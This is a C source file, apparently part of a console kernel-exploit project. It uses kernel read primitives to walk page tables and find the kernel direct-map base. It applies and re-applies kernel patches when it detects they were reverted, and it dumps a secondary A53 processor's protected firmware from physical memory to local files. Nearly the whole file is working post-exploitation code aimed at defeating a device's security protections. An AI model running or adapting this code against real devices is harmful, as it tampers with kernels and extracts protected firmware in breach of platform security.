/* a53_firmware_7.elf — FULL firmware dump via the dmap x16 views.
 *
 * STRIKE 5. The mmu0 recon proved the x16 host-PA view of the firmware is LIVE
 * from the x86:  PA 0x800000000 (= A53-side LMA 0x80000000 x16) returned LIVE
 * content while the direct view reads 0xFF. So the firmware is dumpable RIGHT NOW
 * through the kernel dmap — no MMU modification needed for this part.
 *
 * Extents from the 1.00 reference section map (LMA x16 = host PA):
 *   .text.el3.loader      LMA 0x80000000 size 0x14c60 -> host 0x800000000
 *   .data.el3.loader      LMA 0x80015000 size 0x1838  -> host 0x800150000
 *   .text.controller.dev  LMA 0x80200000 size 0x699c0 -> host 0x802000000
 *   .el2.loader           LMA 0x80240000 size 0xcd8   -> host 0x802400000
 *   .el1.loader           LMA 0x80250000 size 0xd28   -> host 0x802500000
 *   .data.controller.dev  LMA 0x80400000 size 0x508   -> host 0x804000000
 *
 * MCE-safe: every 64 KiB chunk walk-gated in the kernel dmap, exact-size reads,
 * only live (non-FF, non-00) chunks saved. All read-only.
 */

#include "a53_kernel_lib.h"
#include "../src/patch_engine.h"
#include "../src/kernel_offsets_1360.h"

#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

int sceKernelSendNotificationRequest(int device, notify_request_t *req,
                                     size_t size, int mode);

#define PROC_PID     0x0BC
#define PROC_VMSPACE 0x200
#define VM_PML4      0x308
#define VM_CR3       0x310
#define CHUNK        0x10000ull   /* 64 KiB */

static const struct { uint64_t pa; uint64_t size; const char *name; } extents[] = {
    { 0x800000000ull,  0x14c60ull, "el3loader_text" },
    { 0x800150000ull,   0x1838ull, "el3loader_data" },
    { 0x802000000ull,  0x699c0ull, "ctrldev_text" },
    { 0x802400000ull,    0xcd8ull, "el2loader" },
    { 0x802500000ull,    0xd28ull, "el1loader" },
    { 0x804000000ull,     0x508ull, "ctrldev_data" },
};

static int save_file(const char *path, const void *buf, size_t len) {
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) { printf("save failed %s: %s\n", path, strerror(errno)); return -1; }
    ssize_t n = write(fd, buf, len);
    close(fd);
    if (n == (ssize_t)len) { printf("saved %s (%zu B)\n", path, len); return 0; }
    printf("save short %s: %zd/%zu\n", path, (long)n, len);
    return -1;
}

static uint64_t measure_dmap_base(uint32_t mypid, uint64_t *pml4_pa_out) {
    uint64_t head = 0;
    if (kread(g_kernel_base + KOFF_ALLPROC, &head, sizeof(head)) != 0) return 0;
    uint64_t q = head;
    for (int i = 0; q != 0 && i < 500; ++i) {
        uint32_t pid = 0;
        kread(q + PROC_PID, &pid, sizeof(pid));
        if (pid == mypid) {
            uint64_t vm = 0, pml4 = 0, cr3 = 0;
            kread(q + PROC_VMSPACE, &vm, sizeof(vm));
            kread(vm + VM_PML4, &pml4, sizeof(pml4));
            kread(vm + VM_CR3, &cr3, sizeof(cr3));
            *pml4_pa_out = cr3 & ~0xfffull;
            uint64_t base = pml4 - (cr3 & ~0xfffull);
            uint8_t w[16];
            if (kernel_copyout(base | 0x0, w, 16) == 0) return base;
            return 0;
        }
        uint64_t next = 0;
        kread(q, &next, sizeof(next));
        q = next;
    }
    return 0;
}

static int walk_present(uint64_t base, uint64_t pml4_pa, uint64_t va) {
    uint64_t table = pml4_pa;
    const int shifts[4] = { 39, 30, 21, 12 };
    for (int i = 0; i < 4; ++i) {
        uint64_t idx = (va >> shifts[i]) & 0x1ff;
        uint64_t entry = 0;
        if (kernel_copyout(base | (table + idx * 8), &entry, 8) != 0) return 0;
        if (!(entry & 1)) return 0;
        if ((entry & (1ull << 7)) && i < 3) return 1;
        table = entry & 0x000ffffffffff000ull;
    }
    return 1;
}

int main(void) {
    setbuf(stdout, NULL);
    g_kernel_base = resolve_kernel_base();
    printf("[*] image base: 0x%016llx\n", (unsigned long long)g_kernel_base);

    int rc = apply_nolock_patches();
    if (rc != 0) {
        printf("[!] patch FAILED code=%d\n", rc);
        notify("KFPKG fw7: patch FAIL");
        return rc;
    }
    printf("[+] 4 patch sites verified\n");
    notify("KFPKG fw7: running");

    uint32_t mypid = (uint32_t)getpid();
    uint64_t pml4_pa = 0, base = measure_dmap_base(mypid, &pml4_pa);
    if (base == 0 || pml4_pa == 0) {
        printf("[!] dmap base not measurable\n");
        notify("KFPKG fw7: no base");
        return 20;
    }
    printf("[dmap] base = 0x%016llx\n", (unsigned long long)base);

    static uint8_t *buf;
    buf = malloc(CHUNK);
    if (buf == NULL) { printf("[!] malloc failed\n"); return 23; }

    uint64_t total_saved = 0;
    int total_chunks = 0;
    for (size_t e = 0; e < sizeof(extents) / sizeof(extents[0]); ++e) {
        const uint64_t pa = extents[e].pa, size = extents[e].size;
        printf("=== %s: host PA 0x%09llx size 0x%llx ===\n", extents[e].name,
               (unsigned long long)pa, (unsigned long long)size);
        for (uint64_t off = 0; off < size; off += CHUNK) {
            uint64_t len = size - off;
            if (len > CHUNK) len = CHUNK;
            if (!walk_present(base, pml4_pa, base | (pa + off)) ||
                !walk_present(base, pml4_pa,
                              base | (pa + off + len - 0x1000ull))) {
                printf("  +0x%05llx NOT in dmap — skipped\n", (unsigned long long)off);
                continue;
            }
            memset(buf, 0, len);
            if (kernel_copyout(base | (pa + off), buf, len) != 0) {
                printf("  +0x%05llx read FAILED (graceful)\n", (unsigned long long)off);
                continue;
            }
            int ff = 1, z = 1;
            for (uint64_t k = 0; k < len; ++k) {
                if (buf[k] != 0xFF) ff = 0;
                if (buf[k] != 0x00) z = 0;
            }
            if (ff) { printf("  +0x%05llx all-FF (blocked)\n", (unsigned long long)off); continue; }
            if (z)  { printf("  +0x%05llx all-00 (empty)\n", (unsigned long long)off); continue; }
            char path[64];
            snprintf(path, sizeof(path), "/data/a53-fw7-%s-%05llx.bin",
                     extents[e].name, (unsigned long long)off);
            save_file(path, buf, len);
            total_saved += len;
            ++total_chunks;
        }
    }
    printf("[+] total: %d live chunks, %llu KiB saved\n", total_chunks,
           (unsigned long long)(total_saved / 1024));

    if (patches_applied()) {
        printf("[+] final check: all 4 patch sites still in place\n");
    } else {
        notify("KFPKG fw7: REVERT DETECTED");
        apply_nolock_patches();
    }
    notify("KFPKG fw7: done");
    printf("[+] fw7 complete — pull /data/a53-fw7-*.bin\n");
    return 0;
}
